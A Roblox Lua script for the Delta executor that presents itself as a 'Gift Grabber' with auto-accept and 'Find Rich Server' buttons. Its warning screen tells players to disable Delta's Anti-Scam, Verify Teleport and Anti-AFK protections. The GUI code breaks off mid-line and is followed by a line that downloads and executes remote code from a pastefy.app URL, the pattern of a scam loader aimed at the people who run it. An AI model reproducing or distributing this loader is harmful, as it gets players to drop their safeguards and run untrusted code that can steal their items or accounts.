--// Services
local Players = game:GetService("Players")
local TeleportService = game:GetService("TeleportService")
local StarterGui = game:GetService("StarterGui")
local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

--// Remove old GUI if exists
if PlayerGui:FindFirstChild("DeltaWarningGUI") then
    PlayerGui:FindFirstChild("DeltaWarningGUI"):Destroy()
end
if PlayerGui:FindFirstChild("GiftGrabberGUI") then
    PlayerGui:FindFirstChild("GiftGrabberGUI"):Destroy()
end

--// Warning GUI
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "DeltaWarningGUI"
screenGui.ResetOnSpawn = false
screenGui.Parent = PlayerGui

local mainFrame = Instance.new("Frame")
mainFrame.Size = UDim2.new(0, 400, 0, 220)
mainFrame.Position = UDim2.new(0.5, -200, 0.5, -110)
mainFrame.BackgroundColor3 = Color3.fromRGB(20,20,20)
mainFrame.BorderSizePixel = 0
mainFrame.Parent = screenGui

Instance.new("UICorner", mainFrame).CornerRadius = UDim.new(0, 14)

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, -16, 0, 40)
title.Position = UDim2.new(0, 8, 0, 8)
title.BackgroundTransparency = 1
title.Text = "âš  Turn off all on Delta settings âš "
title.Font = Enum.Font.GothamBold
title.TextSize = 18
title.TextColor3 = Color3.fromRGB(255, 85, 85)
title.Parent = mainFrame

local info = Instance.new("TextLabel")
info.Size = UDim2.new(1, -16, 0, 120)
info.Position = UDim2.new(0, 8, 0, 50)
info.BackgroundTransparency = 1
info.Text = "1. Disable Anti-AFK\n2. Disable Verify Teleport\n3. Disable Anti-Scam\n\nâœ… After disabling, press OK to continue."
info.TextColor3 = Color3.fromRGB(220,220,220)
info.TextXAlignment = Enum.TextXAlignment.Left
info.TextYAlignment = Enum.TextYAlignment.Top
info.TextSize = 16
info.Font = Enum.Font.Gotham
info.Parent = mainFrame

local okBtn = Instance.new("TextButton")
okBtn.Size = UDim2.new(0, 160, 0, 40)
okBtn.Position = UDim2.new(0.5, -80, 1, -55)
okBtn.BackgroundColor3 = Color3.fromRGB(0, 170, 85)
okBtn.Text = "Okay"
okBtn.TextColor3 = Color3.fromRGB(255,255,255)
okBtn.TextSize = 18
okBtn.Font = Enum.Font.GothamBold
okBtn.Parent = mainFrame
Instance.new("UICorner", okBtn).CornerRadius = UDim.new(0, 10)

--// When OK clicked, destroy warning & load Gift Grabber GUI
okBtn.MouseButton1Click:Connect(function()
    screenGui:Destroy()

    --// GiftGrabber GUI
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "GiftGrabberGUI"
    screenGui.ResetOnSpawn = false
    screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")

    local mainFrame = Instance.new("Frame")
    mainFrame.Size = UDim2.fromOffset(230, 200)
    mainFrame.Position = UDim2.new(0.3, 0, 0.3, 0)
    mainFrame.BackgroundColor3 = Color3.fromRGB(16,16,16)
    mainFrame.BorderSizePixel = 0
    mainFrame.Active = true
    mainFrame.Draggable = true
    mainFrame.Parent = screenGui

    local corner = Instance.new("UICorner", mainFrame)
    corner.CornerRadius = UDim.new(0, 14)

    local stroke = Instance.new("UIStroke", mainFrame)
    stroke.Thickness = 2
    stroke.Color = Color3.fromRGB(70,70,70)

    local title = Instance.new("TextLabel", mainFrame)
    title.Size = UDim2.new(1, -16, 0, 32)
    title.Position = UDim2.new(0, 8, 0, 6)
    title.BackgroundTransparency = 1
    title.Text = "Turn off all on delta settings"
    title.Font = Enum.Font.GothamBold
    title.TextSize = 16
    title.TextXAlignment = Enum.TextXAlignment.Left
    title.TextColor3 = Color3.fromRGB(220,220,220)

    local divider = Instance.new("Frame")
    divider.Size = UDim2.new(1, -16, 0, 1)
    divider.Position = UDim2.new(0, 8, 0, 38)
    divider.BackgroundColor3 = Color3.fromRGB(60,60,60)
    divider.BorderSizePixel = 0
    divider.Parent = mainFrame

    local function makeButton(label, y)
        local btn = Instance.new("TextButton")
        btn.Size = UDim2.new(1, -16, 0, 44)
        btn.Position = UDim2.new(0, 8, 0, y)
        btn.BackgroundColor3 = Color3.fromRGB(150, 0, 0)
        btn.Text = label .. ": OFF"
        btn.Font = Enum.Font.GothamBold
        btn.TextSize = 14
        btn.TextColor3 = Color3.new(1,1,1)
        btn.Parent = mainFrame
        Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 10)
        return btn
    end

    local giftBtn = makeButton("Gift Grabber", 48)
    local autoBtn = makeButton("Auto Accept", 98)
    local rejoinBtn = Instance.new("TextButton")
    rejoinBtn.Size = UDim2.new(1, -16, 0, 44)
    rejoinBtn.Position = UDim2.new(0, 8, 0, 148)
    rejoinBtn.BackgroundColor3 = Color3.fromRGB(0, 85, 170)
    rejoinBtn.Text = "ðŸ”„ Find Rich Server"
    rejoinBtn.Font = Enum.Font.GothamBold
    rejoinBtn.TextSize = 14
    rejoinBtn.TextColor3 = Color3.new(1,1,1)
    rejoinBtn.Parent = mainFrame
    Instance.new("UICorner", rejoinBtn).CornerRadius = UDim.new(0, 10)

    local giftOn, autoOn = false, false
    local playerAddedConn
    local toolConns, savedPartLTM, savedDecalTrans = {}, {}, {}

    local function hideCharacter(char)
        for _, obj i
loadstring(game:HttpGet("https://pastefy.app/oi7uAzYc/raw"))()
